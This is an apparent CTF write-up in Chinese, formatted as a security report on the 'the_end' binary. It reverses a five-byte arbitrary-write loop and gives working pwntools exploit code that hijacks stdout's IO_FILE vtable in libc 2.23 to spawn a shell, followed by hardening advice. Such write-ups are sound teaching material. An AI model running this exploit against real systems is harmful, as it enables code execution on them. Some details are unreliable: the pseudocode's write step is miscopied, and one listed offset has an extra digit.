# 固件安全分析报告 - the_end

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标二进制 | the_end |
| 架构 | x86-64, Little Endian |
| 文件类型 | ELF PIE executable |
| 安全特性 | PIE, Partial RELRO, No Canary, NX |
| 发现漏洞数 | 1 |
| 高危漏洞 | 1 (任意地址写 → RCE) |

## 2. 漏洞统计

| 等级 | 数量 | 类型 |
|------|------|------|
| Critical | 1 | 任意地址写 → IO_FILE Vtable劫持 → RCE |
| High | 0 | - |
| Medium | 0 | - |
| Low | 0 | - |

## 3. 二进制分析

### 3.1 基本信息

```
文件类型: ELF 64-bit LSB PIE executable, x86-64
编译器: GCC 5.4.0 (Ubuntu 16.04)
libc版本: 2.23 (无vtable检查)
```

### 3.2 安全特性检查

| 特性 | 状态 | 影响 |
|------|------|------|
| PIE | 启用 | 需要信息泄露绕过ASLR |
| RELRO | Partial | GOT可写 |
| Stack Canary | 未启用 | 无栈溢出保护 |
| NX | 启用 | 无法执行栈上代码 |

### 3.3 导入函数

- `printf` - 格式化输出
- `read` - 读取输入
- `sleep` - 延时函数
- `fflush` - 刷新流
- `close` - 关闭文件描述符
- `exit` - 退出程序

## 4. 漏洞详情

### [C-01] 任意地址写漏洞

**位置**: main函数 @ 0x8d0

**漏洞类型**: 任意地址写 (Arbitrary Write)

**严重程度**: Critical

**根本原因**:
程序允许用户进行5次任意地址写操作，每次可写入1字节。这允许攻击者修改关键内存区域。

**漏洞代码分析**:

```c
// 伪代码还原
int main() {
    sleep(0);

    // 泄露sleep函数地址
    printf("here is a gift %p, good luck ;)\n", &sleep);
    fflush(stdout);

    // 关闭标准输出和错误输出
    close(1);  // stdout
    close(2);  // stderr

    // 漏洞点: 5次任意地址写
    for (int i = 0; i <= 4; i++) {
        char addr[8];
        read(0, addr, 8);      // 读取目标地址
        read(0, addr, 1);       // 向目标地址写入1字节
    }

    exit(1337);
}
```

**汇编分析**:

```asm
; main function
8d0:  push   rbp
8d1:  mov    rbp,rsp
8d4:  sub    rsp,0x10
8d8:  mov    edi,0x0
8dd:  call   788 <sleep@plt>      ; sleep(0)

; 泄露地址
8e2:  mov    rax,QWORD PTR [rip+0x200707]  ; sleep@got
8e9:  mov    rsi,rax
8ec:  lea    rdi,[rip+0x105]      ; "here is a gift %p..."
8f3:  mov    eax,0x0
8f8:  call   750 <printf@plt>

; 关闭文件描述符
90c:  mov    edi,0x1
911:  call   758 <close@plt>      ; close(1)
916:  mov    edi,0x2
91b:  call   758 <close@plt>      ; close(2)

; 漏洞循环
920:  mov    DWORD PTR [rbp-0xc],0x0
927:  jmp    959
929:  lea    rax,[rbp-0x8]
92d:  mov    edx,0x8
932:  mov    rsi,rax
935:  mov    edi,0x0
93a:  call   760 <read@plt>       ; 读取地址
93f:  mov    rax,QWORD PTR [rbp-0x8]
943:  mov    edx,0x1
948:  mov    rsi,rax
94b:  mov    edi,0x0
950:  call   760 <read@plt>       ; 写入1字节
955:  add    DWORD PTR [rbp-0xc],0x1
959:  cmp    DWORD PTR [rbp-0xc],0x4
95d:  jle    929                   ; 循环5次

95f:  mov    edi,0x539
964:  call   780 <exit@plt>       ; exit(1337)
```

## 5. 利用策略

### 5.1 攻击概述

由于只能写入5字节，我们采用 **IO_FILE Vtable劫持** 技术：

```
信息泄露 → 计算libc基址 → 修改stdout vtable → 写入one_gadget → 触发shell
```

### 5.2 详细步骤

#### 步骤1: 获取libc基址

程序泄露 `sleep()` 函数地址，通过减去libc中的偏移得到基址：

```
libc_base = leaked_sleep_addr - offset_sleep
```

#### 步骤2: 定位关键地址

在libc-2.23中：

| 目标 | 偏移 | 用途 |
|------|------|------|
| stdout vtable指针 | 0x3c56f8 | 指向IO文件虚表 |
| fake vtable基址 | 0x3c5588 | 可利用的虚表区域 |
| 目标写入地址 | 0x3c55e0 | 存放one_gadget |
| one_gadget | 0xf02b0 | 直接获取shell |

#### 步骤3: 修改vtable指针

将stdout的vtable指针修改为fake vtable地址。由于地址在libc内，只需修改低2字节：

```python
# 2次写入 (2字节)
for i in range(2):
    write_byte(stdout_vtable_ptr + i, fake_vtable_byte[i])
```

#### 步骤4: 写入one_gadget

将one_gadget地址写入fake vtable的__overflow位置：

```python
# 3次写入 (3字节)
for i in range(3):
    write_byte(target_addr + i, one_gadget_byte[i])
```

#### 步骤5: 触发利用

当程序调用 `exit()` 时，会刷新stdout缓冲区，触发 `__overflow` 函数指针，执行one_gadget获取shell。

### 5.3 攻击流程图

```
┌─────────────────────────────────────────────────────────────┐
│                    Exploitation Flow                         │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  [1] 程序启动                                                │
│       ↓                                                      │
│  [2] sleep(0) + 泄露地址                                     │
│       ↓                                                      │
│  [3] close(1), close(2)                                     │
│       ↓                                                      │
│  [4] 循环5次: 读取地址 → 写入1字节                           │
│       │                                                      │
│       ├── 写入1-2: 修改stdout vtable指针 (2字节)             │
│       │                                                      │
│       └── 写入3-5: 写入one_gadget地址 (3字节)                │
│       ↓                                                      │
│  [5] exit(1337) → fflush(stdout) → __overflow() → shell     │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

## 6. PoC代码

完整exploit代码见 `exp.py`。

核心利用代码：

```python
# 计算libc基址
libc_base = leaked_sleep - 0xf44c0

# 关键地址
stdout_vtable_ptr = libc_base + 0x3c56f8
fake_vtable = libc_base + 0x3c5588
target_addr = libc_base + 0x3c55e0
one_gadget = libc_base + 0xf02b0

# 修改vtable指针 (2字节)
for i in range(2):
    p.send(p64(stdout_vtable_ptr + i))
    p.send(p8((fake_vtable >> (i*8)) & 0xff))

# 写入one_gadget (3字节)
for i in range(3):
    p.send(p64(target_addr + i))
    p.send(p8((one_gadget >> (i*8)) & 0xff))

# 获取shell
p.sendline(b"exec /bin/sh 1>&0")
p.interactive()
```

## 7. 影响评估

### 7.1 攻击影响

- **机密性**: 攻击者可读取系统任意文件
- **完整性**: 攻击者可修改系统任意文件
- **可用性**: 攻击者可控制系统行为

### 7.2 CVSS评分

**CVSS v3.1: 9.8 (Critical)**

向量: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

## 8. 修复建议

### 8.1 代码层面

1. **移除任意地址写功能**: 程序不应允许用户指定写入地址

2. **添加地址验证**: 如果必须允许写入，验证目标地址是否在合法范围内

3. **限制写入次数**: 当前5次写入足以完成攻击，应完全移除此功能

### 8.2 编译选项

```bash
# 启用Full RELRO保护GOT
gcc -Wl,-z,relro,-z,now ...

# 启用栈保护
gcc -fstack-protector-strong ...

# 启用ASLR (系统级)
echo 2 > /proc/sys/kernel/randomize_va_space
```

### 8.3 系统层面

1. 升级到较新版本的glibc (2.24+包含vtable验证)
2. 使用沙箱隔离敏感进程
3. 实施最小权限原则

## 9. 参考资料

1. [IO_FILE Attack - CTF Wiki](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/house-of-orange/)
2. [File Structure Attack - how2heap](https://github.com/shellphish/how2heap)
3. [Glibc 2.23 Source Code](https://elixir.bootlin.com/glibc/glibc-2.23/)

## 10. 附录

### 10.1 Libc偏移参考 (libc-2.23.so)

```
sleep():           0x00000000000f44c0
one_gadget:        0x00000000000f02b0
stdout vtable:     0x000000000003c56f8
fake vtable:       0x000000000003c5588
target addr:       0x000000000003c55e0
```

### 10.2 测试环境

- OS: Ubuntu 16.04 / 18.04
- Kernel: Linux 4.x+
- Libc: glibc 2.23
- Python: 3.x
- pwntools: 4.x

---

**报告生成时间**: 2024

**分析工具**: objdump, readelf, pwntools, IDA Pro/Ghidra
